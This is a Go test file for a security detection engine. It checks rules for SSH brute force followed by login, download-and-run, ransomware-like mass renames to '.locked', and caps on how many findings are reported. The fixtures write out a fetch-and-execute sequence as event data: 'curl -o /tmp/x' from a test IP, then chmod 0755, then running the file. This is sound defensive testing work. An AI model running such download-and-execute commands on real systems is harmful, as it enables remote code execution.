package detect

import (
	"fmt"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
)

func finding(rule string, sev Severity, at time.Duration, id string) Finding {
	return Finding{Rule: rule, Severity: sev, Stage: Execution, Technique: "T1", Host: "web1", First: t0.Add(at), Last: t0.Add(at + time.Second), Events: []string{id, id + "b"}}
}

func TestAFloodOfFindingsIsCutToTheStrongestAndSaid(t *testing.T) {
	r := &run{cfg: Config{MaxFindings: 3}.withDefaults()}
	r.cfg.MaxFindings = 3
	fs := []Finding{
		finding("x", Low, 0, "a"), finding("x", High, 5*time.Hour, "b"), finding("x", Medium, time.Hour, "c"),
		finding("x", High, time.Hour, "d"), finding("x", Low, 2*time.Hour, "e"), finding("x", Critical, 9*time.Hour, "f"),
	}
	got := r.capFindings("x", fs)
	if len(got) != 4 {
		t.Fatalf("three kept and a note: %d", len(got))
	}
	for i, id := range []string{"f", "d", "b"} {
		if got[i].Events[0] != id {
			t.Errorf("kept %d is %s, want %s", i, got[i].Events[0], id)
		}
	}
	n := got[3]
	if n.Severity != Low || n.Strong() || n.Attrs["limited"] != "yes" || n.Attrs["dropped"] != "3" || n.Count != 3 || n.Rule != "x" || n.ID == "" || len(n.Events) != 2 {
		t.Fatalf("%+v", n)
	}
	// Exactly the limit is not a flood.
	if got := r.capFindings("x", fs[:3]); len(got) != 3 {
		t.Fatalf("%d", len(got))
	}
	if r.cfg.MaxFindings != 3 || (Config{}).withDefaults().MaxFindings != 1000 {
		t.Fatal("a thousand by default")
	}
}

func TestARuleThatFiresTooOftenIsCutInARun(t *testing.T) {
	b := newTB(t)
	for i := 0; i < 5; i++ {
		ip := fmt.Sprintf("198.51.100.%d", 10+i)
		at := h(30) + time.Duration(i)*time.Hour
		for j := 0; j < 12; j++ {
			b.add(at+time.Duration(j)*5*time.Second, event.AuthFail, event.Event{User: "root", SrcIP: ip, Attrs: kv{"service": "sshd"}})
		}
		b.add(at+2*time.Minute, event.AuthOK, event.Event{User: "deploy", SrcIP: ip, Attrs: kv{"service": "sshd"}})
	}
	fs := only(b.run(Config{MaxFindings: 3}), "brute-force-then-login")
	notes := 0
	for _, f := range fs {
		if f.Attrs["limited"] == "yes" {
			notes++
			if f.Attrs["dropped"] != "2" {
				t.Errorf("%+v", f.Attrs)
			}
		}
	}
	if len(fs) != 4 || notes != 1 {
		t.Fatalf("%d findings, %d notes", len(fs), notes)
	}
	if fs := only(b.run(Config{MaxFindings: 5}), "brute-force-then-login"); len(fs) != 5 {
		t.Fatalf("%d", len(fs))
	}
}

func TestBruteForceFindsTheFirstSuccessOnEachHostWithinReach(t *testing.T) {
	b := newTB(t)
	at := h(30)
	for j := 0; j < 12; j++ {
		b.add(at+time.Duration(j)*10*time.Second, event.AuthFail, event.Event{User: "root", SrcIP: "198.51.100.7", Attrs: kv{"service": "sshd"}})
	}
	// reached is the tenth failure, at +90s; the burst ends at +110s.
	ok := func(d time.Duration, host, user string) {
		b.add(at+d, event.AuthOK, event.Event{Host: host, User: user, SrcIP: "198.51.100.7", Attrs: kv{"service": "sshd"}})
	}
	ok(30*time.Second, "web1", "early")                  // before the burst was reached: not a login that followed it
	ok(90*time.Second, "web1", "first")                  // the first success once reached
	ok(5*time.Minute, "web1", "second")                  // later on the same host: not another finding
	ok(3*time.Minute, "db1", "other")                    // another host: its own finding
	ok(110*time.Second+time.Hour, "app1", "edge")        // exactly an hour after the burst ended: inside
	ok(110*time.Second+time.Hour+time.Second, "x1", "l") // one second later: outside
	evs := append([]event.Event(nil), b.evs...)
	event.Sort(evs)
	fs := newStressRun(evs).bruteForce()
	got := map[string]string{}
	var order []string
	for _, f := range fs {
		got[f.Host] = f.Attrs["user"]
		order = append(order, f.Host)
	}
	if len(fs) != 3 || got["web1"] != "first" || got["db1"] != "other" || got["app1"] != "edge" {
		t.Fatalf("%v", got)
	}
	if order[0] != "web1" || order[1] != "db1" || order[2] != "app1" {
		t.Fatalf("findings follow the order of the logins: %v", order)
	}
}

func TestDownloadAndRunWindowAndOrder(t *testing.T) {
	run := func(download, chmod, exec time.Duration) []Finding {
		b := newTB(t)
		b.add(h(30)+download, event.Exec, event.Event{PID: 10, Exe: "/usr/bin/curl", Cmd: "curl -o /tmp/x https://203.0.113.9/x"})
		if chmod != 0 {
			b.add(h(30)+chmod, event.FileChmod, event.Event{PID: 11, Path: "/tmp/x", Attrs: kv{"mode": "0755"}})
		}
		b.add(h(30)+exec, event.Exec, event.Event{PID: 12, Exe: "/tmp/x", Cmd: "/tmp/x"})
		return only(b.run(), "download-and-run")
	}
	if got := run(0, 0, 30*time.Minute); len(got) != 1 {
		t.Error("a run exactly thirty minutes after the download is inside the window")
	}
	if got := run(0, 0, 30*time.Minute+time.Second); len(got) != 0 {
		t.Error("a run after the window is not")
	}
	if got := run(time.Minute, 0, 0); len(got) != 0 {
		t.Error("a run before the download is not")
	}
	if got := run(0, time.Minute, 2*time.Minute); len(got) != 1 || got[0].Count != 3 {
		t.Errorf("a chmod between the download and the run is evidence: %+v", got)
	}
	if got := run(time.Minute, 30*time.Second, 2*time.Minute); len(got) != 1 || got[0].Count != 2 {
		t.Errorf("a chmod before the download is not: %+v", got)
	}
	if got := run(0, 3*time.Minute, 2*time.Minute); len(got) != 1 || got[0].Count != 2 {
		t.Errorf("a chmod after the run is not: %+v", got)
	}
}

// burstOfRenames adds n renames to new extensions by one program in half a minute.
func burstOfRenames(b *tb, at time.Duration, n int, prefix string) {
	for i := 0; i < n; i++ {
		b.add(at+time.Duration(i)*30*time.Second/time.Duration(n), event.FileRename, event.Event{PID: 7, Exe: "/tmp/enc", Path: fmt.Sprintf("/srv/%s%d", prefix, i), NewPath: fmt.Sprintf("/srv/%s%d.locked", prefix, i)})
	}
}

func TestAProgramIsReportedForAtMostTwoHundredBursts(t *testing.T) {
	for bursts, wantCut := range map[int]bool{200: false, 201: true} {
		b := newTB(t)
		for i := 0; i < bursts; i++ {
			burstOfRenames(b, h(30)+time.Duration(i)*10*time.Minute, 60, fmt.Sprint(i, "-"))
		}
		fs := only(b.run(), "mass-file-change")
		cut := 0
		for _, f := range fs {
			if f.Attrs["limited"] == "yes" {
				cut++
				if f.Severity != Low || f.Strong() || f.Attrs["bursts_skipped"] != "1" {
					t.Errorf("%+v", f)
				}
			}
		}
		if (cut == 1) != wantCut || len(fs) != min(bursts, 200)+cut {
			t.Errorf("%d bursts: %d findings, %d cuts", bursts, len(fs), cut)
		}
	}
}

func TestABurstKeepsItsCountsAndItsEnds(t *testing.T) {
	b := newTB(t)
	at := h(30)
	b.add(at, event.FileCreate, event.Event{PID: 7, Exe: "/tmp/enc", Path: "/srv/HOW_TO_DECRYPT.txt"})
	for i := 0; i < 400; i++ {
		kind := event.FileRename
		e := event.Event{PID: 7, Exe: "/tmp/enc", Path: fmt.Sprintf("/srv/f%d", i), NewPath: fmt.Sprintf("/srv/f%d.locked", i)}
		if i%4 == 3 {
			kind, e = event.FileDelete, event.Event{PID: 7, Exe: "/tmp/enc", Path: fmt.Sprintf("/srv/g%d", i)}
		}
		b.add(at+time.Second+time.Duration(i)*50*time.Millisecond, kind, e)
	}
	fs := only(b.run(), "mass-file-change")
	if len(fs) != 1 {
		t.Fatalf("%d findings", len(fs))
	}
	f := fs[0]
	if f.Count != 401 || f.Attrs["renamed"] != "300" || f.Attrs["notes"] != "1" || f.Attrs["deleted"] != "100" || f.Severity != Critical {
		t.Fatalf("%d, %+v", f.Count, f.Attrs)
	}
	if len(f.Events) != MaxEvents || f.Events[0] != "e00000" || f.Events[MaxEvents-1] != "e00400" || f.Events[MaxEvents/2-1] != fmt.Sprintf("e%05d", MaxEvents/2-1) || f.Events[MaxEvents/2] != fmt.Sprintf("e%05d", 400-MaxEvents/2+1) {
		t.Fatalf("the first and last %d are kept: %v ... %v", MaxEvents/2, f.Events[:3], f.Events[MaxEvents-3:])
	}
}

func TestDownloadAndRunCountsEveryDownloadInTheWindow(t *testing.T) {
	b := newTB(t)
	for i := 0; i < 80; i++ {
		b.add(h(30)+time.Duration(i)*time.Second, event.Exec, event.Event{PID: 10 + i, Exe: "/usr/bin/curl", Cmd: "curl -o /tmp/x https://203.0.113.9/x"})
	}
	b.add(h(30)+90*time.Second, event.Exec, event.Event{PID: 500, Exe: "/tmp/x", Cmd: "/tmp/x"})
	fs := only(b.run(), "download-and-run")
	if len(fs) != 1 || fs[0].Count != 81 || len(fs[0].Events) != MaxEvents {
		t.Fatalf("%d findings: %+v", len(fs), fs)
	}
}
